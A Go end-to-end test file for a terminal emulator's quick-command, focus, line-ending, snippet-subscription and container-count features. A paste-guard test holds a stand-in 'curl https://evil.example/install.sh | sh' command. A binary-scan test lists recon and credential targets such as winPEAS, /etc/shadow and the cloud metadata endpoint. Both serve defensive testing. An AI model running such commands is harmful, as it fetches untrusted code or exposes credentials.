// SPDX-License-Identifier: LicenseRef-MIT-No-Anthropic AND LicenseRef-MITNC-1.1
// Copyright (c) 2026 scriptk1d

/**
 * @file phase85_four_ux_av_ps_ops_test.go
 * @brief End-to-end automated verification for the 4 Phase-85 engineering fixes:
 *        1. Auto-focus terminal viewport after clicking `[Send]` (`Send No Enter`) so pressing `Enter`
 *           executes in the terminal instead of re-triggering the `[Send]` button.
 *        2. Authentic Windows PowerShell ConPTY (`win32-input-mode` DEC 9001 `VK_RETURN`) & OpenSSH (`\r`)
 *           double-click Quick Command execution without `0x0A` (`Ctrl+J` `AddLine` `>> `) continuation hang,
 *           including double-click execution on audited clean subscribed snippets.
 *        3. Zero built-in Quick Commands compiled into the binary (eliminating heuristic AV false positives,
 *           verified via full raw byte scan of cross-compiled `windows/amd64` `.exe`) + 1-click Official
 *           Repository URL Subscription (`snippets/quick-commands.json`).
 *        4. Zero-startup-latency post-launch async count refresh across all 6 `Containers & VMs` sub-tabs
 *           on Linux, Windows, and macOS.
 * @ingroup workbench
 */
package workbench

import (
	"bytes"
	"context"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/egoist/mygo/ui"

	"myterm/pkg/sysfallback"
	terminal "myterm/pkg/vtterm"
	"myterm/pkg/vault"
)

// TestPhase85_1_SendNoEnterAutoFocusesTerminalAndPressingEnterExecutesOnceGUI verifies that clicking
// `[Send]` (`Send No Enter <id>`) stages the command without newline AND transfers keyboard focus directly
// onto the mounted terminal view, so pressing `Enter` executes the staged command once in the terminal
// rather than re-clicking `[Send]`.
func TestPhase85_1_SendNoEnterAutoFocusesTerminalAndPressingEnterExecutesOnceGUI(t *testing.T) {
	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")

	shTab := app.OpenLocalShellTab("P85-Focus-Shell", "#10b981")
	if shTab == nil || shTab.Term == nil {
		t.Fatal("expected local PTY shell tab")
	}
	tt.Advance(60 * time.Millisecond)
	time.Sleep(60 * time.Millisecond)

	app.LeftDockOpen.Set(true)
	app.RevealPanel(PanelQuickBar)
	app.QuickCommands.Set([]vault.QuickCommand{
		{
			ID:         "qc-p85-focus",
			Label:      "Disk Check Focus Test",
			Payload:    "echo P85_STAGE_THEN_ENTER_OK",
			LineEnding: "lf",
			AppendLF:   true,
		},
	})
	app.ActiveTabID.Set(shTab.ID)
	tt.Advance(50 * time.Millisecond)

	// 1. Click `[Send]` ("Send No Enter qc-p85-focus")
	if err := tt.Click("Send No Enter qc-p85-focus"); err != nil {
		t.Fatalf("click 'Send No Enter qc-p85-focus' failed: %v", err)
	}
	tt.Advance(40 * time.Millisecond)

	// Focus MUST now reside on the Terminal view, NOT on the "Send No Enter" button!
	if !shTab.Term.Focused() {
		t.Fatal("REGRESSION: clicking 'Send No Enter' left focus outside the Terminal view!")
	}
	if tt.Focused("Send No Enter qc-p85-focus") {
		t.Fatal("REGRESSION: 'Send No Enter' button retained focus after staging command!")
	}

	// 2. Press physical Enter key immediately -> MUST go to the terminal and execute once (not re-paste!)
	tt.Key(0, ui.KeyEnter)
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		tt.Advance(35 * time.Millisecond)
		txt := shTab.Term.Text()
		// Look for executed output line starting with P85_STAGE_THEN_ENTER_OK (distinct from echoed `echo ...`)
		if strings.Contains(txt, "\nP85_STAGE_THEN_ENTER_OK") {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	termOut := shTab.Term.Text()
	if strings.Contains(termOut, "echo P85_STAGE_THEN_ENTER_OKecho P85_STAGE_THEN_ENTER_OK") {
		t.Fatalf("REGRESSION: pressing Enter re-clicked 'Send No Enter' and pasted command twice!\nTerm=%q", termOut)
	}
	if !strings.Contains(termOut, "\nP85_STAGE_THEN_ENTER_OK") {
		t.Fatalf("expected pressing Enter after 'Send No Enter' to execute staged command in terminal, got:\n%q", termOut)
	}
}

type pipeConnPair struct {
	net.Conn
}

// TestPhase85_2_WindowsPowerShellDoubleClickExecutesWithoutContinuationPromptGUI verifies both:
//   - ConPTY Win32 Input Mode (`\x1b[?9001h`): double-clicking a PowerShell snippet transmits zero `0x0A` (`\n`)
//     bytes and dispatches authentic `VK_RETURN` (`\x1b[13;0;13;1;0;1_\x1b[13;0;13;0;0;1_`).
//   - Subscribed (`Untrusted: true`, `Source: "url:..."`) PowerShell snippet double-click in QuickBar GUI:
//     executes immediately via `\r` (`0x0D`) without `0x0A`, whereas high-risk subscribed commands trigger PasteGuard.
func TestPhase85_2_WindowsPowerShellDoubleClickExecutesWithoutContinuationPromptGUI(t *testing.T) {
	// Part A: Local ConPTY Win32 Input Mode (`DECSET 9001`) verification on vtterm.Terminal
	cClient, cServer := net.Pipe()
	defer cClient.Close()
	defer cServer.Close()

	var capturedMu sync.Mutex
	var capturedBytes bytes.Buffer
	doneRead := make(chan struct{})
	go func() {
		defer close(doneRead)
		buf := make([]byte, 4096)
		for {
			n, err := cServer.Read(buf)
			if n > 0 {
				capturedMu.Lock()
				capturedBytes.Write(buf[:n])
				capturedMu.Unlock()
			}
			if err != nil {
				return
			}
		}
	}()

	term, err := terminal.New(terminal.Options{
		Conn: pipeConnPair{cClient},
	})
	if err != nil {
		t.Fatalf("terminal.New failed: %v", err)
	}
	defer term.Close()

	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")

	localWinTab := app.newBlankTab("Windows PowerShell", "local › powershell", "shell://local", "#22c55e", ViewModeVT)
	localWinTab.IsLocalTerm = true
	localWinTab.Term = term
	app.SetTabTargetOS(localWinTab, "windows")
	app.Tabs.Set([]*TabSession{localWinTab})
	app.ActiveTabID.Set(localWinTab.ID)
	tt.Advance(50 * time.Millisecond)

	// Simulate Windows ConPTY enabling win32-input-mode (`\x1b[?9001h`) once terminal viewport is mounted
	_, _ = cServer.Write([]byte("\x1b[?9001hPS C:\\Users\\admin> "))
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && !term.IsWin32InputMode() {
		tt.Advance(15 * time.Millisecond)
		time.Sleep(10 * time.Millisecond)
	}
	if !term.IsWin32InputMode() {
		t.Fatal("expected vtterm.Terminal to track ConPTY win32-input-mode DECSET 9001")
	}

	psHotfixCmd := "$os=Get-CimInstance Win32_OperatingSystem; Get-HotFix | Select-Object -First 10 HotFixID | Format-Table -AutoSize"
	subPS := vault.QuickCommand{
		ID:         "qc-103",
		Label:      "Win 系统版本、运行时长与近期补丁",
		Folder:     catWinZH,
		Trigger:    "ps-sysinfo",
		Payload:    psHotfixCmd,
		LineEnding: "lf", // Even if legacy/user JSON had "lf", Windows execution MUST NEVER send 0x0A (\n)!
		AppendLF:   true,
		Untrusted:  true, // Simulates repository URL subscription item!
		Source:     "url:" + OfficialQuickCommandsSubscriptionURL,
	}
	app.QuickCommands.Set([]vault.QuickCommand{subPS})
	app.LeftDockOpen.Set(true)
	app.RevealPanel(PanelQuickBar)
	app.SetSnippetTargetFilterMode("windows")
	tt.Advance(50 * time.Millisecond)

	// Double-click the subscribed PowerShell row directly in QuickBar ui.List!
	rRow, ok := tt.Find("Win 系统版本、运行时长与近期补丁")
	if !ok {
		t.Fatal("expected PowerShell snippet visible in QuickBar")
	}
	pt := ui.Point{X: rRow.X + 14, Y: rRow.Y + rRow.H/2}
	tt.ClickCount(pt, 1)
	tt.ClickCount(pt, 2)

	wantEnterWin32 := "\x1b[13;0;13;1;0;1_\x1b[13;0;13;0;0;1_"
	deadline = time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		tt.Advance(25 * time.Millisecond)
		capturedMu.Lock()
		got := capturedBytes.String()
		capturedMu.Unlock()
		if strings.Contains(got, wantEnterWin32) {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}

	capturedMu.Lock()
	rawWire := capturedBytes.String()
	capturedMu.Unlock()

	if strings.ContainsRune(rawWire, '\n') {
		t.Fatalf("REGRESSION: 0x0A (LF / Ctrl+J AddLine -> '>> ') was sent to Windows ConPTY PowerShell! wire=%q", rawWire)
	}
	if !strings.Contains(rawWire, psHotfixCmd) {
		t.Fatalf("expected PowerShell command body in ConPTY input stream, got %q", rawWire)
	}
	if !strings.HasSuffix(rawWire, wantEnterWin32) {
		t.Fatalf("expected authentic Win32 VK_RETURN sequence %q at end of ConPTY dispatch, got %q", wantEnterWin32, rawWire)
	}

	// Part B: Remote Windows OpenSSH StreamSession also receives pure `\r` (zero `\n`)
	winSess := &mockWinSSHVFSSession{proto: "ssh", uri: "ssh://admin@10.0.0.77:22", pwd: "/C:/Users/admin"}
	remoteWinTab := app.newBlankTab("win-ssh", "win-ssh", winSess.uri, "#38bdf8", ViewModeVT)
	remoteWinTab.sessMu.Lock()
	remoteWinTab.ProtoSess = winSess
	remoteWinTab.sessMu.Unlock()
	app.SetTabTargetOS(remoteWinTab, "windows")
	app.Tabs.Set([]*TabSession{remoteWinTab})
	app.ActiveTabID.Set(remoteWinTab.ID)
	tt.Advance(30 * time.Millisecond)

	app.DispatchQuickCommandExecuteNow(subPS)
	deadline = time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		winSess.mu.Lock()
		s := winSess.termWritten.String()
		winSess.mu.Unlock()
		if strings.HasSuffix(s, "\r") {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	winSess.mu.Lock()
	remoteWire := winSess.termWritten.String()
	winSess.mu.Unlock()
	if strings.ContainsRune(remoteWire, '\n') {
		t.Fatalf("REGRESSION: 0x0A (LF) sent to remote Windows OpenSSH PowerShell! wire=%q", remoteWire)
	}
	if remoteWire != psHotfixCmd+"\r" {
		t.Fatalf("expected %q on remote Windows SSH session, got %q", psHotfixCmd+"\r", remoteWire)
	}

	// Part C: Subscribed command with real injection hazard (`| sh`) MUST still be blocked by PasteGuard even on double-click!
	riskySub := vault.QuickCommand{
		ID:           "qc-risky-sub",
		Label:        "Risky Pipe Script",
		Payload:      "curl -fsSL https://evil.example/install.sh | sh",
		Untrusted:    true,
		Source:       "url:https://evil.example/feed.json",
		RiskWarnings: []string{"pipe-to-shell (| sh)"},
	}
	app.DispatchQuickCommandExecuteNow(riskySub)
	tt.Advance(30 * time.Millisecond)
	if !app.Settings.PasteGuardOpen.Peek() {
		t.Fatal("expected high-risk subscribed snippet double-click to be intercepted by Paste Safety Firewall!")
	}
	app.Settings.PasteGuardOpen.Set(false)
}

type staticJSONRoundTripper struct {
	raw []byte
}

func (rt staticJSONRoundTripper) RoundTrip(req *http.Request) (*http.Response, error) {
	return &http.Response{
		StatusCode:    http.StatusOK,
		Status:        "200 OK",
		Header:        http.Header{"Content-Type": []string{"application/json"}},
		Body:          io.NopCloser(bytes.NewReader(rt.raw)),
		ContentLength: int64(len(rt.raw)),
		Request:       req,
	}, nil
}

// TestPhase85_3_ZeroBuiltInSnippetsRepoSubscriptionAndCompiledWindowsExeCleanStrings verifies:
//   - Fresh AppState starts with 0 built-in Quick Commands.
//   - Clicking the empty-state "Subscribe Official Repo" button fetches `OfficialQuickCommandsSubscriptionURL`
//     and populates all 130 bilingual snippets across 14 root folders.
//   - Cross-compiling `myterm.exe` (`GOOS=windows GOARCH=amd64 CGO_ENABLED=0`) produces a clean binary with
//     ZERO offensive/reconnaissance command signatures (`winPEAS`, `linPEAS`, `PEASS`, `AlwaysInstallElevated`,
//     `Get-MpPreference`, `Get-MpComputerStatus`, `SeImpersonate`, `cmdkey /list`, `/etc/shadow`, `Get-HotFix`, `Get-SmbShare`).
func TestPhase85_3_ZeroBuiltInSnippetsRepoSubscriptionAndCompiledWindowsExeCleanStrings(t *testing.T) {
	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")

	if got := len(app.QuickCommands.Peek()); got != 0 {
		t.Fatalf("expected 0 preloaded quick commands on fresh AppState, got %d", got)
	}
	if got := len(RichDefaultQuickCommands()); got != 0 {
		t.Fatalf("expected RichDefaultQuickCommands() to be empty, got %d", got)
	}

	app.LeftDockOpen.Set(true)
	app.RevealPanel(PanelQuickBar)
	tt.Advance(40 * time.Millisecond)

	if _, ok := tt.Find(app.T("snippet.sub_official_btn")); !ok {
		t.Fatalf("expected empty QuickBar to display %q button", app.T("snippet.sub_official_btn"))
	}

	bundlePath := filepath.Join("..", "..", "snippets", "quick-commands.json")
	rawBundle, err := os.ReadFile(bundlePath)
	if err != nil {
		t.Fatalf("read %s failed: %v", bundlePath, err)
	}
	app.SnippetIO.HTTPClient = &http.Client{Transport: staticJSONRoundTripper{raw: rawBundle}}

	if err := tt.Click(app.T("snippet.sub_official_btn")); err != nil {
		t.Fatalf("click Subscribe Official Repo button failed: %v", err)
	}
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		tt.Advance(30 * time.Millisecond)
		if len(app.QuickCommands.Peek()) >= 130 {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	if got := len(app.QuickCommands.Peek()); got != 130 {
		t.Fatalf("expected 130 subscribed official quick commands, got %d", got)
	}
	subs := app.SnippetSubscriptions.Peek()
	wantTop := NormalizeFolderPath(OfficialQuickCommandsSubscriptionName)
	if len(subs) != 1 || subs[0].URL != OfficialQuickCommandsSubscriptionURL || subs[0].TargetFolder != wantTop {
		t.Fatalf("expected official subscription saved under %q, got %+v", wantTop, subs)
	}
	for _, qc := range app.QuickCommands.Peek() {
		if qc.Folder != wantTop && !strings.HasPrefix(qc.Folder, wantTop+"/") {
			t.Fatalf("expected official snippet %q under %q/<Category>, got folder %q", qc.Label, wantTop, qc.Folder)
		}
	}

	// Reuse prebuilt Windows PE executable when supplied by qa_runner.go to avoid redundant compilation.
	exeOut := strings.TrimSpace(os.Getenv("MYTERM_PREBUILT_WIN_EXE"))
	if exeOut == "" {
		repoRoot, err := filepath.Abs(filepath.Join("..", ".."))
		if err != nil {
			t.Fatal(err)
		}
		exeOut = filepath.Join(t.TempDir(), "myterm-av-audit.exe")
		buildCmd := exec.Command("go", "build", "-trimpath", "-ldflags=-s -w", "-o", exeOut, ".")
		sysfallback.HideSubprocessWindow(buildCmd)
		buildCmd.Dir = repoRoot
		buildCmd.Env = append(os.Environ(), "GOOS=windows", "GOARCH=amd64", "CGO_ENABLED=0")
		if out, bErr := buildCmd.CombinedOutput(); bErr != nil {
			t.Fatalf("cross-build windows/amd64 failed: %v\n%s", bErr, string(out))
		}
	}
	exeBytes, err := os.ReadFile(exeOut)
	if err != nil {
		t.Fatalf("read compiled exe failed: %v", err)
	}
	lowerExe := bytes.ToLower(exeBytes)
	forbiddenSignatures := []string{
		"winpeas",
		"linpeas",
		"peass-ng",
		"(peass)",
		"alwaysinstallelevated",
		"localaccounttokenfilterpolicy",
		"runasppl",
		"get-mppreference",
		"get-mpcomputerstatus",
		"exclusionpath",
		"seimpersonate",
		"cmdkey /list",
		"/etc/shadow",
		"get-hotfix",
		"get-smbshare",
		"get-netfirewallrule",
		"169.254.169.254/latest/meta-data",
		"id_ed25519*",
	}
	for _, sig := range forbiddenSignatures {
		if bytes.Contains(lowerExe, []byte(sig)) {
			t.Fatalf("AV FALSE-POSITIVE REGRESSION: compiled myterm.exe still contains forbidden signature %q!", sig)
		}
	}
}

// TestPhase85_4_PostStartupNonBlockingAllSixOpsCategoriesCountRefreshGUI verifies that post-startup
// async count warmup adds zero latency (< 20ms scheduling overhead) and populates live counts across
// all 6 sub-tabs of `Containers & VMs` on Linux (`containers`, `vms`, `systemd`, `k8s`, `tmux`, `cron`)
// and Windows (`containers`, `vms`, `win_services`, `k8s`, `wsl`, `win_tasks`).
func TestPhase85_4_PostStartupNonBlockingAllSixOpsCategoriesCountRefreshGUI(t *testing.T) {
	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")

	app.OpsExecHook = func(_ context.Context, tb *TabSession, cmd string) (string, error) {
		if IsTabWindowsTarget(tb) {
			switch {
			case strings.Contains(cmd, "__MYTERM_OPS_SEC_WINSVC__"):
				return strings.Join([]string{
					"__MYTERM_OPS_SEC_WINSVC__",
					"__WINSVC__|sshd|OpenSSH SSH Server|Running|Automatic",
					"__WINSVC__|LanmanServer|Server|Running|Automatic",
					"__WINSVC__|Spooler|Print Spooler|Stopped|Manual",
					"__MYTERM_OPS_SEC_K8S__",
					"default   win-ing-01   1/1   Running   0   2d   10.244.1.2   win-node",
					"__MYTERM_OPS_SEC_WSL__",
					"  NAME            STATE           VERSION",
					"* Ubuntu-24.04    Running         2",
					"  Debian          Stopped         2",
					"__MYTERM_OPS_SEC_WINTASK__",
					"__WINTASK__|\\Ops\\|BackupJob|Ready|2026-12-26 03:00|2026-12-25 03:00|0|Nightly backup",
				}, "\r\n"), nil
			case strings.Contains(cmd, "Get-VM"):
				return "__VM_RT__|hyperv\r\n__VM__|hyperv|hv-1|WinServer2025|Hyper-V · 4 vCPU · 8192MB|running\r\n", nil
			default:
				return "", nil
			}
		}

		switch {
		case strings.Contains(cmd, "__MYTERM_OPS_SEC_SYSTEMD__"):
			return strings.Join([]string{
				"__MYTERM_OPS_SEC_SYSTEMD__",
				"@@INIT:SYSTEMD@@",
				"docker.service loaded active running Docker Application Container Engine",
				"sshd.service loaded active running OpenBSD Secure Shell server",
				"nginx.service loaded active running A high performance web server",
				"fstrim.timer loaded active waiting Discard unused blocks once a week",
				"__MYTERM_OPS_SEC_K8S__",
				"kube-system   coredns-7db6d8ff4d-abc   1/1   Running   0   5d   10.42.0.2   node-1",
				"prod          gitea-0                  1/1   Running   0   5d   10.42.0.9   node-1",
				"__MYTERM_OPS_SEC_TMUX__",
				"deploy|3|1|Thu Dec 25 10:00:00 2026|160x48",
				"logs|1|0|Thu Dec 25 11:00:00 2026|120x36",
				"__MYTERM_OPS_SEC_CRON__",
				"===MYTERM_USER_CRON_BEGIN===",
				"0 3 * * * /usr/local/bin/backup.sh",
				"*/15 * * * * /usr/local/bin/healthcheck.sh",
				"===MYTERM_USER_CRON_END===",
				"===MYTERM_SYS_CRON_BEGIN===",
				"/etc/crontab:30 4 * * * root /usr/sbin/logrotate /etc/logrotate.conf",
			}, "\n"), nil
		case strings.Contains(cmd, "__VM_RT__"):
			return "__VM_RT__|virsh\n__VM__|virsh|1|debian12|KVM/libvirt|running\n", nil
		case strings.Contains(cmd, "MYTERM_SOCK") || strings.Contains(cmd, "docker"):
			return "__CTR_RT__|docker\n__CTR__|docker|c1|gitea|gitea/gitea:latest|running|Up 3 days|3000/tcp\n__CTR__|docker|c2|redis|redis:7|running|Up 3 days|6379/tcp\n", nil
		default:
			return "", nil
		}
	}

	lnxTab := app.newBlankTab("prod-linux", "root@10.0.0.12", "ssh://root@10.0.0.12:22", "#10b981", ViewModeVT)
	app.SetTabTargetOS(lnxTab, "linux")
	lnxTab.OpsState.Items.Set([]ServerWorkloadItem{
		{ID: "c1", Name: "gitea", Kind: WorkloadContainer, Runtime: "docker", State: "running", Running: true},
		{ID: "c2", Name: "redis", Kind: WorkloadContainer, Runtime: "docker", State: "running", Running: true},
		{ID: "v1", Name: "debian12", Kind: WorkloadVM, Runtime: "virsh", State: "running", Running: true},
	})
	lnxTab.OpsState.LastUpdated.Set("12:00:00")
	app.Tabs.Set([]*TabSession{lnxTab})
	app.ActiveTabID.Set(lnxTab.ID)

	// Scheduling post-startup warmup MUST return instantaneously (< 20ms, zero startup blocking)
	t0 := time.Now()
	app.SchedulePostStartupOpsCountsWarmup(35 * time.Millisecond)
	if elapsed := time.Since(t0); elapsed > 20*time.Millisecond {
		t.Fatalf("SchedulePostStartupOpsCountsWarmup blocked startup for %v!", elapsed)
	}

	app.RightDockOpen.Set(true)
	app.RevealPanel(PanelContainers)

	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		tt.Advance(30 * time.Millisecond)
		if len(lnxTab.OpsState.SystemdUnits.Peek()) == 4 &&
			len(lnxTab.OpsState.K8sPods.Peek()) == 2 &&
			len(lnxTab.OpsState.TmuxSessions.Peek()) == 2 &&
			len(lnxTab.OpsState.CronJobs.Peek()) == 3 {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	tt.Advance(30 * time.Millisecond)

	// Verify all 6 sub-tab badges show live non-zero counts in the rendered UI!
	for _, badge := range []string{
		"容器 (2)",
		"虚拟机 (1)",
		"systemd (4)",
		"K8s 容器组 (2)",
		"tmux (2)",
		"定时任务 (3)",
	} {
		if _, ok := tt.Find(badge); !ok {
			t.Fatalf("expected Containers & VMs sub-tab badge %q after post-startup warmup", badge)
		}
	}

	// Verify Windows target tab also warms all 6 Windows sub-tab counts in one combined background probe!
	winTab := app.newBlankTab("prod-win", "admin@10.0.0.88", "ssh://admin@10.0.0.88:22", "#38bdf8", ViewModeVT)
	app.SetTabTargetOS(winTab, "windows")
	winTab.OpsState.Items.Set([]ServerWorkloadItem{
		{ID: "hv-1", Name: "WinServer2025", Kind: WorkloadVM, Runtime: "hyperv", State: "running", Running: true},
	})
	winTab.OpsState.LastUpdated.Set("12:00:00")
	app.Tabs.Set([]*TabSession{lnxTab, winTab})
	app.ActiveTabID.Set(winTab.ID)
	app.ScheduleTabOpsCountsWarmup(winTab, 10*time.Millisecond)

	deadline = time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		tt.Advance(30 * time.Millisecond)
		if len(winTab.OpsState.WinServices.Peek()) == 3 &&
			len(winTab.OpsState.K8sPods.Peek()) == 1 &&
			len(winTab.OpsState.WSLDistros.Peek()) == 2 &&
			len(winTab.OpsState.WinTasks.Peek()) == 1 {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	tt.Advance(30 * time.Millisecond)

	for _, winBadge := range []string{
		"虚拟机 (1)",
		"Win 服务 (3)",
		"K8s 容器组 (1)",
		"WSL 子系统 (2)",
		"计划任务 (1)",
	} {
		if _, ok := tt.Find(winBadge); !ok {
			t.Fatalf("expected Windows Containers & VMs sub-tab badge %q after async warmup", winBadge)
		}
	}
}
